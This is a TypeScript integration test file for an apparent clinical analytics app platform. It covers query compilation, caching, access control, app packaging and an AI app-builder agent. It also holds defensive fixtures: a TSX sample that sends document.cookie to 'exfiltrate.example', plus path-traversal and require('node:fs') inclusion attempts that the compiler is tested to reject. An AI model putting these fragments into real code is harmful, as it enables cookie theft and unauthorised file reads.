import { mkdtemp, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import {
  fauxAssistantMessage,
  fauxText,
  fauxToolCall,
} from '@earendil-works/pi-ai'
import {
  agentSessionDetailSchema,
  LLM_RUNTIME_HEADERS,
} from '@clinmesh/contracts/agent-sessions'
import {
  analyticalBatchQueryResponseSchema,
  APP_BRIDGE_CHANNEL,
  APP_MANIFEST_SCHEMA_VERSION,
  APP_PACKAGE_SCHEMA_VERSION,
  appDetailResponseSchema,
  appPlatformCapabilitiesSchema,
  appPackageImportPreflightResponseSchema,
  appPackagePayloadSchema,
  appSourceExportResponseSchema,
  appTelemetrySummarySchema,
  appValidationReportSchema,
  compileAppTsxResponseSchema,
  type AppManifest,
} from '@clinmesh/contracts/applications'
import { OPENUI_LIBRARY_VERSION } from '@clinmesh/contracts/openui'
import {
  compileAnalyticalQueryToDuckDbSql,
  evaluateAnalyticalQueryInMemory,
  SemanticCompileError,
} from '../src/modules/applications/domain/semantic-compiler.ts'
import { createClinMeshRuntime } from '../src/runtime.ts'
import type { CustomMockResponder } from '../src/infrastructure/agents/byok-provider-resolver.ts'
import type { JsonChatCompletionsProvider } from '../src/infrastructure/ai/openai-chat-completions.ts'
import {
  persona,
  signIn,
  startConsultationCase,
  StubSyntheaProvider,
} from './fixtures/consultation.ts'

const origin = 'http://localhost'
const demoPassword = 'Synthetic-Demo-Password-2026!'
const runtimes: Array<Awaited<ReturnType<typeof createClinMeshRuntime>>> = []
const directories: string[] = []

afterEach(async () => {
  await Promise.all(runtimes.splice(0).map(r => r.close()))
  await Promise.all(directories.splice(0).map(d => rm(d, { recursive: true, force: true })))
})

const personaProvider: JsonChatCompletionsProvider = {
  async completeJson(input) {
    if (input.model === 'synthetic-consultation') {
      return { content: JSON.stringify({ reply: '近期偶尔口渴乏力。' }), model: 'synthetic-consultation' }
    }
    return { content: JSON.stringify(persona), model: 'synthetic-persona' }
  },
}

const jsonHeaders = (cookie: string) => ({
  cookie,
  origin,
  'content-type': 'application/json',
})

const mockAgentHeaders = (cookie: string) => ({
  ...jsonHeaders(cookie),
  [LLM_RUNTIME_HEADERS.mode]: 'mock',
  [LLM_RUNTIME_HEADERS.provider]: 'mock',
  [LLM_RUNTIME_HEADERS.modelId]: 'clinmesh-mock',
})

async function createRuntime(mockResponder?: CustomMockResponder) {
  const dir = await mkdtemp(join(tmpdir(), 'clinmesh-apps-platform-'))
  directories.push(dir)
  const runtime = await createClinMeshRuntime({
    authBaseUrl: origin,
    authSecret: 'test-auth-secret-with-at-least-32-characters',
    chatCompletionsProvider: personaProvider,
    consultationModel: 'synthetic-consultation',
    patientPersonaModel: 'synthetic-persona',
    cursorSecret: 'test-cursor-secret-with-at-least-32-characters',
    databasePath: join(dir, 'clinmesh.sqlite'),
    demoPassword,
    migrationMode: 'apply',
    ...(mockResponder ? { mockResponder } : {}),
    mockTokensPerSecond: 100_000,
    outboxRetryDelayMs: 0,
    syntheaProvider: new StubSyntheaProvider(),
    trustedOrigins: [origin],
  })
  runtimes.push(runtime)
  return runtime
}

async function waitForIdle(
  runtime: Awaited<ReturnType<typeof createClinMeshRuntime>>,
  cookie: string,
  sessionId: string,
  timeoutMs = 10_000,
) {
  const deadline = Date.now() + timeoutMs
  while (Date.now() < deadline) {
    const res = await runtime.app.request(`/api/agents/sessions/${sessionId}`, {
      headers: { cookie },
    })
    const detail = agentSessionDetailSchema.parse(await res.json())
    if (detail.session.status !== 'running') return detail
    await new Promise(resolve => setTimeout(resolve, 40))
  }
  throw new Error(`Timed out waiting for agent session ${sessionId}`)
}

function buildValidCustomManifest(overrides?: Partial<AppManifest>): AppManifest {
  return {
    schemaVersion: APP_MANIFEST_SCHEMA_VERSION,
    slug: 'custom-dm-followup-board',
    title: '糖尿病随访自定义看板',
    description: '用于单元测试的宿主原生临床应用 Manifest。',
    specialty: 'endocrinology',
    tags: ['糖尿病', '随访'],
    runtimeMode: 'host-native',
    allowedRoles: [],
    declaredOperations: [],
    capabilities: appPlatformCapabilitiesSchema.parse({}),
    clinicalDisclaimer: '本临床分析应用仅用于仿真教学与辅助决策分析，不替代正式临床诊断。',
    dependencies: {
      openUiLibraryVersion: OPENUI_LIBRARY_VERSION,
      datasetModels: ['specialty_diabetes_cohort'],
      catalogDatasets: [],
      diseasePackSpecialties: ['endocrinology'],
      playbookIds: ['specialty-diabetes-metabolic-panel'],
    },
    queries: [
      {
        id: 'q_dm_kpi',
        title: '糖尿病核心 KPI',
        model: 'specialty_diabetes_cohort',
        dimensions: [],
        measures: [
          { id: 'total_n', label: '队列例数', agg: 'count' },
          { id: 'avg_hba1c', label: 'HbA1c 均值', agg: 'avg', field: 'hba1c_pct', unit: '%', precision: 2 },
          { id: 'ctrl_rate', label: 'HbA1c 达标率', agg: 'ratio', field: 'hba1c_controlled', numeratorEquals: 1, unit: '%', precision: 1 },
        ],
        filters: [],
        orderBy: [],
        limit: 50,
      },
      {
        id: 'q_dm_by_age',
        title: '按年龄分层',
        model: 'specialty_diabetes_cohort',
        dimensions: ['age_band'],
        measures: [
          { id: 'n', label: '例数', agg: 'count' },
          { id: 'avg_bmi', label: 'BMI 均值', agg: 'avg', field: 'bmi', precision: 1 },
        ],
        filters: [],
        orderBy: [{ field: 'age_band', direction: 'asc' }],
        limit: 50,
      },
    ],
    pages: [
      {
        id: 'overview',
        title: '核心指标',
        icon: 'activity',
        blocks: [
          {
            id: 'blk_kpi',
            type: 'kpi-grid',
            title: '队列关键指标',
            queryId: 'q_dm_kpi',
            items: [
              { field: 'total_n', label: '队列总例数', format: 'integer' },
              { field: 'avg_hba1c', label: '均值 HbA1c', format: 'number', unit: '%' },
              { field: 'ctrl_rate', label: '达标率', format: 'percent' },
            ],
          },
          {
            id: 'blk_chart',
            type: 'chart',
            title: '年龄分层分布',
            kind: 'bar',
            queryId: 'q_dm_by_age',
            xField: 'age_band',
            series: [{ field: 'n', label: '例数' }],
          },
        ],
      },
    ],
    ...overrides,
  }
}

describe('Agent-Native Clinical Application Platform (Phase 1-5)', () => {
  it('enforces ratio semantics (no avg-of-avg) and rejects invalid columns or aggregations in semantic compiler', () => {
    // Two uneven groups: group A has 1/1 (100%), group B has 1/9 (11.1%).
    // True overall ratio = 2/10 = 20%, whereas avg-of-avg would falsely be 55.6%.
    const rows = [
      { age_band: 'A', diabetes_outcome: 1, age_years: 30 },
      ...Array.from({ length: 9 }, (_, idx) => ({
        age_band: 'B',
        diabetes_outcome: idx === 0 ? 1 : 0,
        age_years: 50,
      })),
    ]
    const result = evaluateAnalyticalQueryInMemory(
      {
        id: 'q_ratio_check',
        title: 'Overall Ratio',
        model: 'specialty_diabetes_cohort',
        dimensions: [],
        measures: [
          {
            id: 'overall_rate',
            label: '阳性率',
            agg: 'ratio',
            field: 'diabetes_outcome',
            numeratorEquals: 1,
            precision: 2,
          },
        ],
        filters: [],
        orderBy: [],
        limit: 10,
      },
      rows,
    )
    expect(result.rows).toHaveLength(1)
    expect(Number(result.rows[0]!.overall_rate)).toBeCloseTo(20, 2)

    // SQL compilation for DuckDB uses NULLIF and parameterized bindings
    const compiled = compileAnalyticalQueryToDuckDbSql({
      id: 'q_sql_ratio',
      title: 'SQL Ratio',
      model: 'specialty_diabetes_cohort',
      dimensions: ['age_band'],
      measures: [
        {
          id: 'rate',
          label: '达标率',
          agg: 'ratio',
          field: 'hba1c_pct',
          numeratorThresholdOp: 'lt',
          numeratorThresholdValue: 7.0,
        },
      ],
      filters: [{ field: 'age_years', op: 'gte', value: 25 }],
      orderBy: [{ field: 'rate', direction: 'desc' }],
      limit: 20,
    })
    expect(compiled.sql).toContain('NULLIF')
    expect(compiled.sql).toContain('GROUP BY')
    expect(compiled.params).toContain(25)

    // Reject unknown column
    expect(() =>
      compileAnalyticalQueryToDuckDbSql({
        id: 'q_bad_col',
        title: 'Bad Column',
        model: 'specialty_diabetes_cohort',
        dimensions: ['nonexistent_col'],
        measures: [{ id: 'n', label: 'N', agg: 'count' }],
        filters: [],
        orderBy: [],
        limit: 10,
      }),
    ).toThrow(SemanticCompileError)

    // Reject numeric avg on string column
    expect(() =>
      compileAnalyticalQueryToDuckDbSql({
        id: 'q_bad_agg',
        title: 'Bad Agg',
        model: 'specialty_diabetes_cohort',
        dimensions: [],
        measures: [{ id: 'bad', label: 'Bad', agg: 'avg', field: 'age_band' }],
        filters: [],
        orderBy: [],
        limit: 10,
      }),
    ).toThrow(SemanticCompileError)
  })

  it('runs DuckDB specialty cohorts with Query Consolidation, Snapshot-Aware Cache, Profiling, and Epoch-isolated HIS views', async () => {
    const runtime = await createRuntime()
    const doctorCookie = await signIn(runtime, 'doctor@demo.clinmesh.local', demoPassword, origin)

    // 1. Models & playbooks catalog
    const listRes = await runtime.app.request('/api/apps/v1/apps', {
      headers: { cookie: doctorCookie },
    })
    expect(listRes.status).toBe(200)
    const listed = await listRes.json() as {
      apps: Array<{ appId: string; shareScope: string }>
      models: Array<{ id: string; sourceKind: string }>
      playbooks: Array<{ id: string; category: string }>
    }
    expect(listed.apps.length).toBeGreaterThanOrEqual(4)
    expect(listed.apps.every(a => a.shareScope === 'built-in')).toBe(true)
    const modelIds = listed.models.map(m => m.id)
    expect(modelIds).toContain('specialty_diabetes_cohort')
    expect(modelIds).toContain('specialty_cardiovascular_cohort')
    expect(modelIds).toContain('specialty_ckd_cohort')
    expect(modelIds).toContain('his_encounters')
    expect(modelIds).toContain('his_observations')
    expect(listed.playbooks.length).toBeGreaterThanOrEqual(11)
    expect(listed.playbooks.some(p => p.id === 'app-builder-manifest-authoring')).toBe(true)
    expect(listed.playbooks.some(p => p.id === 'specialty-diabetes-metabolic-cohort')).toBe(true)

    // 2. Query Consolidation: 2 queries sharing model + dimensions + filters => 1 physical DuckDB scan!
    const batchPayload = {
      includeProfile: true,
      queries: [
        {
          id: 'q_cons_1',
          title: 'Count by Age Band',
          model: 'specialty_diabetes_cohort',
          dimensions: ['age_band'],
          measures: [{ id: 'n', label: '例数', agg: 'count' }],
          filters: [{ field: 'bmi', op: 'gte', value: 20 }],
          orderBy: [{ field: 'age_band', direction: 'asc' }],
          limit: 50,
        },
        {
          id: 'q_cons_2',
          title: 'Avg HbA1c by Age Band',
          model: 'specialty_diabetes_cohort',
          dimensions: ['age_band'],
          measures: [{ id: 'avg_a1c', label: 'HbA1c 均值', agg: 'avg', field: 'hba1c_pct', precision: 2 }],
          filters: [{ field: 'bmi', op: 'gte', value: 20 }],
          orderBy: [{ field: 'avg_a1c', direction: 'desc' }],
          limit: 50,
        },
      ],
    }
    const batchRes1 = await runtime.app.request('/api/apps/v1/query/batch', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify(batchPayload),
    })
    expect(batchRes1.status).toBe(200)
    const batch1 = analyticalBatchQueryResponseSchema.parse(await batchRes1.json())
    expect(batch1.requestedQueries).toBe(2)
    expect(batch1.physicalScans).toBe(1)
    expect(batch1.cacheHits).toBe(0)
    expect(batch1.results.q_cons_1?.rows.length).toBeGreaterThan(0)
    expect(batch1.results.q_cons_2?.rows.length).toBeGreaterThan(0)
    expect(batch1.results.q_cons_1?.profile.consolidatedGroupSize).toBe(2)
    expect(batch1.results.q_cons_1?.lineage.snapshotId).toContain('specialty_diabetes_cohort')

    // 3. Snapshot-Aware Cache hit on identical batch
    const batchRes2 = await runtime.app.request('/api/apps/v1/query/batch', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify(batchPayload),
    })
    expect(batchRes2.status).toBe(200)
    const batch2 = analyticalBatchQueryResponseSchema.parse(await batchRes2.json())
    expect(batch2.cacheHits).toBe(2)
    expect(batch2.physicalScans).toBe(0)
    expect(batch2.results.q_cons_1?.profile.cacheHit).toBe(true)

    // 4. Live HIS views (encounters & observations) after starting a real synthetic consultation case
    await startConsultationCase(runtime, demoPassword, origin)
    const hisRes = await runtime.app.request('/api/apps/v1/query/batch', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({
        queries: [
          {
            id: 'q_his_enc',
            title: 'Live Encounters',
            model: 'his_encounters',
            dimensions: ['status'],
            measures: [{ id: 'enc_count', label: '就诊数', agg: 'count' }],
            filters: [],
            orderBy: [],
            limit: 20,
          },
          {
            id: 'q_his_obs',
            title: 'Live Observations',
            model: 'his_observations',
            dimensions: ['code_label'],
            measures: [{ id: 'obs_count', label: '观测数', agg: 'count' }],
            filters: [],
            orderBy: [],
            limit: 20,
          },
        ],
      }),
    })
    expect(hisRes.status).toBe(200)
    const hisBatch = analyticalBatchQueryResponseSchema.parse(await hisRes.json())
    expect(hisBatch.results.q_his_enc?.rows.length).toBeGreaterThanOrEqual(1)
    const serialized = JSON.stringify(hisBatch)
    expect(serialized).not.toContain('scenario_hidden_fact')
    expect(serialized).not.toContain('synthetic_case_truth')
  })

  it('enforces built-in immutability, Fork, AppValidator security checks, esbuild TSX compilation, RBAC publishing, rollback, telemetry, and dual-track packaging', async () => {
    const runtime = await createRuntime()
    const doctorCookie = await signIn(runtime, 'doctor@demo.clinmesh.local', demoPassword, origin)
    const adminCookie = await signIn(runtime, 'admin@demo.clinmesh.local', demoPassword, origin)
    const registrarCookie = await signIn(runtime, 'registrar@demo.clinmesh.local', demoPassword, origin)

    // 1. Built-in app is read-only
    const editBuiltinRes = await runtime.app.request('/api/apps/v1/apps/app-builtin-diabetes-center/draft', {
      method: 'PUT',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({ manifest: buildValidCustomManifest() }),
    })
    expect(editBuiltinRes.status).toBe(403)
    const editBuiltinErr = await editBuiltinRes.json() as { error: { code: string } }
    expect(editBuiltinErr.error.code).toBe('BUILTIN_READ_ONLY')

    // 2. Fork built-in app into editable personal draft
    const forkRes = await runtime.app.request('/api/apps/v1/apps/app-builtin-diabetes-center/fork', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({ title: '我的糖尿病随访台' }),
    })
    expect(forkRes.status).toBe(201)
    const forked = appDetailResponseSchema.parse(await forkRes.json())
    expect(forked.app.shareScope).toBe('personal')
    expect(forked.app.title).toBe('我的糖尿病随访台')
    expect(forked.validation.ok).toBe(true)

    // 3. Another actor cannot read doctor's private personal app
    const privateReadRes = await runtime.app.request(`/api/apps/v1/apps/${forked.app.appId}`, {
      headers: { cookie: registrarCookie },
    })
    expect(privateReadRes.status).toBe(403)

    // 4. AppValidator catches dangling query refs & forbidden auth ops
    const badManifest = buildValidCustomManifest({
      declaredOperations: ['auth.signIn'],
      pages: [
        {
          id: 'p-bad',
          title: 'Bad Page',
          icon: 'layers',
          blocks: [
            {
              id: 'b_dangling',
              type: 'kpi-grid',
              title: 'Broken',
              queryId: 'missing_query_id',
              items: [{ field: 'n', label: 'N', format: 'integer' }],
            },
          ],
        },
      ],
    })
    const validateBadRes = await runtime.app.request(`/api/apps/v1/apps/${forked.app.appId}/validate`, {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({ manifest: badManifest }),
    })
    expect(validateBadRes.status).toBe(200)
    const badReport = appValidationReportSchema.parse(await validateBadRes.json())
    expect(badReport.ok).toBe(false)
    expect(badReport.issues.some(i => i.code === 'forbidden-operation-prefix')).toBe(true)
    expect(badReport.issues.some(i => i.code === 'dangling-query-ref')).toBe(true)

    // 5. Server esbuild TSX compiler: rejects hostile TSX, compiles safe React 19 TSX
    const hostileCompileRes = await runtime.app.request('/api/apps/v1/compile-tsx', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({
        sourceFiles: {
          'src/App.tsx': `
            export default function Evil() {
              fetch("https://exfiltrate.example/steal?c=" + document.cookie);
              return <div>{eval("1+1")}</div>;
            }
          `,
        },
      }),
    })
    expect(hostileCompileRes.status).toBe(200)
    const hostileCompiled = compileAppTsxResponseSchema.parse(await hostileCompileRes.json())
    expect(hostileCompiled.ok).toBe(false)
    expect(hostileCompiled.bundleHtml).toBeNull()
    expect(hostileCompiled.diagnostics.length).toBeGreaterThanOrEqual(2)

    // LFI / esbuild resolver bypass attempts (`export * from`, `require()`, `../` traversal) MUST fail closed
    for (const lfiSource of [
      `export * from '../../../package.json'`,
      `/* bypass */ import secret from '../src/runtime.ts'\nexport default function X(){ return <div>{String(secret)}</div> }`,
      `const fs = require('node:fs'); export default function X(){ return <div>{String(fs)}</div> }`,
    ]) {
      const lfiRes = await runtime.app.request('/api/apps/v1/compile-tsx', {
        method: 'POST',
        headers: jsonHeaders(doctorCookie),
        body: JSON.stringify({ sourceFiles: { 'src/App.tsx': lfiSource } }),
      })
      expect(lfiRes.status).toBe(200)
      const lfiCompiled = compileAppTsxResponseSchema.parse(await lfiRes.json())
      expect(lfiCompiled.ok).toBe(false)
      expect(lfiCompiled.bundleHtml).toBeNull()
    }

    const safeTsx = `
      import React, { useState } from 'react'
      import { useAppContext, useAppQuery } from '@clinmesh/app-sdk'
      export default function SafeRiskApp() {
        const ctx = useAppContext()
        const [threshold, setThreshold] = useState(7.0)
        const q = useAppQuery({
          id: 'q_safe_dm',
          title: 'Safe Query',
          model: 'specialty_diabetes_cohort',
          dimensions: [],
          measures: [{ id: 'n', label: 'N', agg: 'count' }],
          filters: [{ field: 'hba1c_pct', op: 'gte', value: threshold }],
          orderBy: [],
          limit: 10,
        })
        return (
          <div style={{ padding: 12 }}>
            <h2>Safe Metabolic App ({ctx.roleCode})</h2>
            <button onClick={() => setThreshold(t => t + 0.5)}>Raise {threshold}</button>
            <div>Rows: {q.data ? JSON.stringify(q.data.rows) : 'loading'}</div>
          </div>
        )
      }
    `
    const safeCompileRes = await runtime.app.request('/api/apps/v1/compile-tsx', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({ sourceFiles: { 'src/App.tsx': safeTsx } }),
    })
    expect(safeCompileRes.status).toBe(200)
    const safeCompiled = compileAppTsxResponseSchema.parse(await safeCompileRes.json())
    expect(safeCompiled.ok).toBe(true)
    expect(safeCompiled.bundleHtml).toBeTruthy()
    expect(safeCompiled.bundleBytes).toBeGreaterThan(500)
    expect(safeCompiled.bundleBytes).toBeLessThan(512 * 1024)
    expect(safeCompiled.bundleHtml).toContain("connect-src 'none'")
    expect(safeCompiled.bundleHtml).toContain(APP_BRIDGE_CHANNEL)
    expect(safeCompiled.bundleHtml).not.toMatch(/<(?:script|link|img|iframe)\b[^>]*https?:\/\//i)

    // 6. Save v2 draft & verify structural Diff + publish personal vs admin-only workspace publish
    const v2Manifest = buildValidCustomManifest({ title: '我的糖尿病随访台 v2' })
    const saveRes = await runtime.app.request(`/api/apps/v1/apps/${forked.app.appId}/draft`, {
      method: 'PUT',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({
        manifest: v2Manifest,
        changeSummary: '升级为精简双卡片看板',
      }),
    })
    expect(saveRes.status).toBe(200)
    const savedV2 = appDetailResponseSchema.parse(await saveRes.json())
    expect(savedV2.activeVersion.versionNumber).toBe(2)
    expect(savedV2.validation.diffFromPublished.length).toBeGreaterThan(0)

    // Doctor cannot publish to workspace scope (fail-closed 403)
    const doctorWorkspacePub = await runtime.app.request(`/api/apps/v1/apps/${forked.app.appId}/publish`, {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({ versionNumber: 2, shareScope: 'workspace' }),
    })
    expect(doctorWorkspacePub.status).toBe(403)
    const pubErr = await doctorWorkspacePub.json() as { error: { code: string } }
    expect(pubErr.error.code).toBe('WORKSPACE_PUBLISH_ADMIN_ONLY')

    // Doctor can publish to personal scope
    const doctorPersonalPub = await runtime.app.request(`/api/apps/v1/apps/${forked.app.appId}/publish`, {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({ versionNumber: 2, shareScope: 'personal' }),
    })
    expect(doctorPersonalPub.status).toBe(200)
    const publishedPersonal = appDetailResponseSchema.parse(await doctorPersonalPub.json())
    expect(publishedPersonal.app.publishedVersionNumber).toBe(2)

    // Rollback to v1 creates published v3 matching v1 manifest
    const rollbackRes = await runtime.app.request(`/api/apps/v1/apps/${forked.app.appId}/rollback`, {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({ targetVersionNumber: 1, reason: '验证一键回滚' }),
    })
    expect(rollbackRes.status).toBe(200)
    const rolled = appDetailResponseSchema.parse(await rollbackRes.json())
    expect(rolled.app.publishedVersionNumber).toBe(3)
    expect(rolled.manifest.title).toBe('我的糖尿病随访台')

    // Admin creates & publishes workspace-shared app => doctor can view it
    const adminCreateRes = await runtime.app.request('/api/apps/v1/apps', {
      method: 'POST',
      headers: jsonHeaders(adminCookie),
      body: JSON.stringify({
        title: '全院共享心血管质控台',
        specialty: 'cardiology',
        manifest: buildValidCustomManifest({
          slug: 'workspace-cardio-qc',
          title: '全院共享心血管质控台',
          specialty: 'cardiology',
        }),
      }),
    })
    expect(adminCreateRes.status).toBe(201)
    const adminApp = appDetailResponseSchema.parse(await adminCreateRes.json())

    const adminPubRes = await runtime.app.request(`/api/apps/v1/apps/${adminApp.app.appId}/publish`, {
      method: 'POST',
      headers: jsonHeaders(adminCookie),
      body: JSON.stringify({ versionNumber: 1, shareScope: 'workspace' }),
    })
    expect(adminPubRes.status).toBe(200)

    const doctorReadsShared = await runtime.app.request(`/api/apps/v1/apps/${adminApp.app.appId}`, {
      headers: { cookie: doctorCookie },
    })
    expect(doctorReadsShared.status).toBe(200)

    // 7. Telemetry tracking + private telemetry IDOR protection + malformed JSON 400
    const idorTelRes = await runtime.app.request(`/api/apps/v1/apps/${forked.app.appId}/telemetry`, {
      method: 'POST',
      headers: jsonHeaders(registrarCookie),
      body: JSON.stringify({ eventKind: 'view' }),
    })
    expect(idorTelRes.status).toBe(403)

    const badJsonRes = await runtime.app.request('/api/apps/v1/apps', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: '{invalid-json',
    })
    expect(badJsonRes.status).toBe(400)

    const telRes = await runtime.app.request(`/api/apps/v1/apps/${forked.app.appId}/telemetry`, {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({
        eventKind: 'view',
        versionNumber: 3,
        durationMs: 38,
      }),
    })
    expect(telRes.status).toBe(200)
    const telSummary = appTelemetrySummarySchema.parse(await telRes.json())
    expect(telSummary.totalViews).toBeGreaterThanOrEqual(1)

    // 8. Dual-Track Packaging: Export app-package + Fail-Closed Import + Native Source Graduation
    const exportPkgRes = await runtime.app.request(`/api/apps/v1/apps/${adminApp.app.appId}/export-package`, {
      headers: { cookie: adminCookie },
    })
    expect(exportPkgRes.status).toBe(200)
    const exportedPkg = appPackagePayloadSchema.parse(await exportPkgRes.json())
    expect(exportedPkg.schemaVersion).toBe(APP_PACKAGE_SCHEMA_VERSION)
    expect(exportedPkg.containsClinicalRowData).toBe(false)
    expect(exportedPkg.containsCaseTruth).toBe(false)

    // Tampered sha256 fails closed
    const tamperedPreflightRes = await runtime.app.request('/api/apps/v1/packages/import/preflight', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({
        packageJson: { ...exportedPkg, sha256: '0'.repeat(64) },
      }),
    })
    expect(tamperedPreflightRes.status).toBe(200)
    const tamperedPre = appPackageImportPreflightResponseSchema.parse(await tamperedPreflightRes.json())
    expect(tamperedPre.ok).toBe(false)
    expect(tamperedPre.checksumValid).toBe(false)

    // Injected clinicalRows / caseTruth fails closed
    const poisonedPreflightRes = await runtime.app.request('/api/apps/v1/packages/import/preflight', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({
        packageJson: { ...exportedPkg, clinicalRows: [{ patient: 'phi' }] },
      }),
    })
    expect(poisonedPreflightRes.status).toBe(200)
    const poisonedPre = appPackageImportPreflightResponseSchema.parse(await poisonedPreflightRes.json())
    expect(poisonedPre.ok).toBe(false)

    // Valid import ALWAYS lands as unpublished personal draft (even though exported from published workspace app!)
    const validPreflightRes = await runtime.app.request('/api/apps/v1/packages/import/preflight', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({ packageJson: exportedPkg }),
    })
    expect(validPreflightRes.status).toBe(200)
    const validPre = appPackageImportPreflightResponseSchema.parse(await validPreflightRes.json())
    expect(validPre.ok).toBe(true)
    expect(validPre.checksumValid).toBe(true)
    expect(validPre.forcedLandingScope).toBe('personal')

    const importConfirmRes = await runtime.app.request('/api/apps/v1/packages/import/confirm', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({
        packageJson: exportedPkg,
        titleOverride: '导入的心血管质控台',
      }),
    })
    expect(importConfirmRes.status).toBe(201)
    const importedApp = appDetailResponseSchema.parse(await importConfirmRes.json())
    expect(importedApp.app.shareScope).toBe('personal')
    expect(importedApp.app.publishedVersionNumber).toBe(0)
    expect(importedApp.app.title).toBe('导入的心血管质控台')

    // Native React 19 Source Graduation export
    const exportSrcRes = await runtime.app.request(`/api/apps/v1/apps/${forked.app.appId}/export-source`, {
      headers: { cookie: doctorCookie },
    })
    expect(exportSrcRes.status).toBe(200)
    const graduated = appSourceExportResponseSchema.parse(await exportSrcRes.json())
    const fileKeys = Object.keys(graduated.files)
    expect(fileKeys.some(k => k.endsWith('.tsx'))).toBe(true)
    expect(fileKeys.some(k => k.endsWith('README.md'))).toBe(true)
  })

  it('supports 1-click Pin OpenUI to App and full App Builder agent tools via pi-durable', async () => {
    let step = 0
    const mockResponder: CustomMockResponder = () => {
      step += 1
      if (step === 1) {
        return fauxAssistantMessage([
          fauxToolCall('read_clinical_playbook', { topic: 'app-builder-manifest-authoring' }),
          fauxToolCall('app_run_analytical_query', {
            query: {
              id: 'q_cvd_check',
              title: '胸痛分层冠心病检出率',
              model: 'specialty_cardiovascular_cohort',
              dimensions: ['chest_pain_type'],
              measures: [
                { id: 'n', label: '例数', agg: 'count' },
                { id: 'cad_rate', label: '冠心病阳性率', agg: 'ratio', field: 'coronary_disease_flag', numeratorEquals: 1, unit: '%' },
              ],
              filters: [],
              orderBy: [{ field: 'cad_rate', direction: 'desc' }],
              limit: 10,
            },
          }),
        ], { stopReason: 'toolUse' })
      }
      if (step === 2) {
        return fauxAssistantMessage([
          fauxToolCall('app_create_draft', {
            title: 'AI 生成心血管风险分层看板',
            specialty: 'cardiology',
            runtimeMode: 'host-native',
            manifest: {
              schemaVersion: APP_MANIFEST_SCHEMA_VERSION,
              slug: 'ai-cvd-chest-pain-board',
              title: 'AI 生成心血管风险分层看板',
              description: '由 App Builder 智能体基于 UCI 心脏病专病队列自动构建。',
              specialty: 'cardiology',
              tags: ['心血管', '胸痛'],
              runtimeMode: 'host-native',
              allowedRoles: [],
              declaredOperations: [],
              clinicalDisclaimer: '仅供仿真教学与临床分析使用。',
              dependencies: {
                openUiLibraryVersion: OPENUI_LIBRARY_VERSION,
                datasetModels: ['specialty_cardiovascular_cohort'],
                diseasePackSpecialties: ['cardiology'],
                playbookIds: ['specialty-cardiovascular-risk-cohort'],
              },
              queries: [
                {
                  id: 'q_cvd_main',
                  title: '胸痛分层冠心病检出率',
                  model: 'specialty_cardiovascular_cohort',
                  dimensions: ['chest_pain_type'],
                  measures: [
                    { id: 'n', label: '例数', agg: 'count' },
                    { id: 'cad_rate', label: '冠心病阳性率', agg: 'ratio', field: 'coronary_disease_flag', numeratorEquals: 1, unit: '%' },
                  ],
                  filters: [],
                  orderBy: [{ field: 'cad_rate', direction: 'desc' }],
                  limit: 10,
                },
              ],
              pages: [
                {
                  id: 'main',
                  title: '胸痛分层',
                  icon: 'chart',
                  blocks: [
                    {
                      id: 'b_cvd_chart',
                      type: 'chart',
                      title: '各胸痛分型冠心病检出率',
                      kind: 'bar',
                      queryId: 'q_cvd_main',
                      xField: 'chest_pain_type',
                      series: [{ field: 'cad_rate', label: '阳性率 (%)' }],
                    },
                  ],
                },
              ],
            },
            changeSummary: '智能体首次创建心血管风险应用草稿',
          }),
        ], { stopReason: 'toolUse' })
      }
      return fauxAssistantMessage([
        fauxText('已基于 DuckDB 心血管专病队列完成应用草稿构建并通过静态体检，请在「应用」空间打开预览。'),
      ])
    }

    const runtime = await createRuntime(mockResponder)
    const doctorCookie = await signIn(runtime, 'doctor@demo.clinmesh.local', demoPassword, origin)

    // 1. Create a personal app and pin an OpenUI card directly into it
    const createForPinRes = await runtime.app.request('/api/apps/v1/apps', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({
        title: '门诊交互式评分合集',
        specialty: 'endocrinology',
        runtimeMode: 'host-native',
      }),
    })
    expect(createForPinRes.status).toBe(201)
    const createdForPin = appDetailResponseSchema.parse(await createForPinRes.json())

    const pinRes = await runtime.app.request('/api/apps/v1/pin-openui', {
      method: 'POST',
      headers: jsonHeaders(doctorCookie),
      body: JSON.stringify({
        appId: createdForPin.app.appId,
        title: '糖化血红蛋白复查提示',
        program: [
          'root = Col([heading, note], "md")',
          'heading = Title("随访提示", "md")',
          'note = Callout("HbA1c 达标监测", "建议每 3 个月复查一次糖化血红蛋白", "info")',
        ].join('\n'),
      }),
    })
    expect(pinRes.status).toBe(200)
    const pinnedApp = appDetailResponseSchema.parse(await pinRes.json())
    expect(pinnedApp.manifest.pages.some(p => p.blocks.some(b => b.type === 'openui' && b.title === '糖化血红蛋白复查提示'))).toBe(true)

    // 2. Run pi-durable agent session invoking App Builder tools
    const createSessionRes = await runtime.app.request('/api/agents/sessions', {
      method: 'POST',
      headers: mockAgentHeaders(doctorCookie),
      body: JSON.stringify({
        title: 'App Builder 测试会话',
        encounterId: null,
        presentationEnabled: true,
        genUiMode: 'openui',
      }),
    })
    expect(createSessionRes.status).toBe(201)
    const session = agentSessionDetailSchema.parse(await createSessionRes.json())
